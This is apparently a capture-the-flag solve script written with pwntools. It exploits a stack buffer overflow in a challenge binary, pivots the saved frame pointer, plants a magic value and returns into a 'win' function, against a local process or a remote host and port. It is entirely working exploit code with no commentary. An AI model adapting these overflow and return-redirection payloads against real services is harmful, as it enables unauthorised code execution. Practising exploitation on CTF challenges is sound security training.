from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'a' * 0x20 + p(exe.sym['state'] + 0x18) + p(exe.sym['vuln'] + 12)
    _send(b'Who are you?', payload)
    payload = b'a' * 7 + p(0xf1eeee2d) * 3 + p(exe.sym['state'] + 0x20) + p(exe.sym['win'])
    _send(b'Who are you?', payload)
    check()

if __name__ == "__main__":
    main()
